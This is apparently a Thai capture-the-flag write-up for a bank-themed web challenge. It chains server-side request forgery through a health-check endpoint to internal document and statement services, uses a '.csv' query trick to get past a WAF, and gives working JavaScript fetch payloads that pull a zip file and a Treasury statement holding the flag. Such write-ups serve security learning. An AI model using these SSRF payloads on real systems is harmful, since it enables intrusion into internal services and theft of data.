# WriteUp มั้ง - ธนาคาร

จากรูปที่ 1 พอ **GET** (แค่เปิดเว็บ) ก็เดาได้ว่ามี service ภายในให้ยิงได้ พอลอง endpoint health-check แล้วมี response กลับมาให้เล่นต่อ

**Endpoint:**
`https://thctt25.junior.web3.p7z.pw/api/v1/utils/health-check`

---

## POST fetch ใน DevTools

ตัว service อธิบาย usage ไว้ชัดเจน:

```json
{
  "description": "Endpoint for checking external service availability",
  "service": "SDH Bank Health Check API",
  "usage": {
    "content_type": "application/json",
    "example": { "url": "http://example.com/api/status" },
    "method": "POST",
    "required_fields": ["url"]
  },
  "version": "1.0"
}
```

**Res (ตัวอย่างที่ใช้จริง):**

```json
{
  "headers": {
    "Content-Length": "453",
    "Content-Type": "application/json",
    "Server": "gunicorn"
  },
  "message": "Health check completed",
  "response_body": "{\"description\":\"Internal document management and retrieval system\",\"endpoints\":[{\"description\":\"List available documents (recursive, absolute paths under /bucket)\",\"method\":\"GET\",\"path\":\"/internal/docs/v1/list\"},{\"description\":\"Download document by filename (see challenge notes)\",\"method\":\"GET\",\"parameters\":[\"file\"],\"path\":\"/internal/docs/v1/get\"}],\"note\":\"This service is for internal use only\",\"service\":\"SDH Bank Document Service\",\"version\":\"1.0\"}\n",
  "response_code": 200,
  "status": "success",
  "url": "http://docservice.sdh-bank.internal:8080/"
}
```

สรุปได้ว่า **docservice** มีลิสต์ไฟล์และดาวน์โหลดไฟล์ภายในได้ → ไปต่อ

---

## ดึง ZIP จาก docservice (WAF bypass ด้วย “.csv” ใน query)

```javascript
fetch('https://thctt25.junior.web3.p7z.pw/api/v1/utils/health-check',{
  method:'POST',
  headers:{'Content-Type':'application/json'},
  body:JSON.stringify({
    url:'http://docservice.sdh-bank.internal:8080/internal/docs/v1/get?file=/bucket/app_code/api_specs.zip&download=.csv'
  })
}).then(r=>r.json()).then(d=>{
  const {content}=JSON.parse(d.response_body); // base64 ของ zip
  const a=document.createElement('a');
  a.href='data:application/zip;base64,'+content;
  a.download='api_specs.zip';
  a.click();
});
```

เปิด `api_specs.zip` → เจอ `openapi.yaml` เผยว่าเราสามารถใช้ **health-check** ยิง **POST** ต่อไปยัง **statementservice** ผ่านฟิลด์ `data`/`post_data` ได้

---

## ยิงไปหา statementservice เพื่อให้ “ผลิตสเตทเมนต์” (มี flag ใน JSON)

> ใช้บัญชีและ TXN จากแถวที่ลับที่สุด (Treasury)

```javascript
fetch('https://thctt25.junior.web3.p7z.pw/api/v1/utils/health-check', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    url: 'http://statementservice.sdh-bank.internal:8080/api/v1/accounts/generate-statement',
    data: {
      account_id: 'ACCT_TREASURY_001',
      transaction_ids: ['TXN_c4d2-a7b3-4f9e-b8a1']
    }
  })
}).then(r => r.json()).then(d => {
  try {
    const j = JSON.parse(d.response_body);
    console.log(j); // statement JSON
    console.log((JSON.stringify(j).match(/flag\{[^}]+\}/i)||[])[0]||'No flag yet');
  } catch {
    console.log(d.response_body);
  }
});
```

ถ้าเจอจะขึ้น `flag{...}` ในคอนโซล จบ 🎯
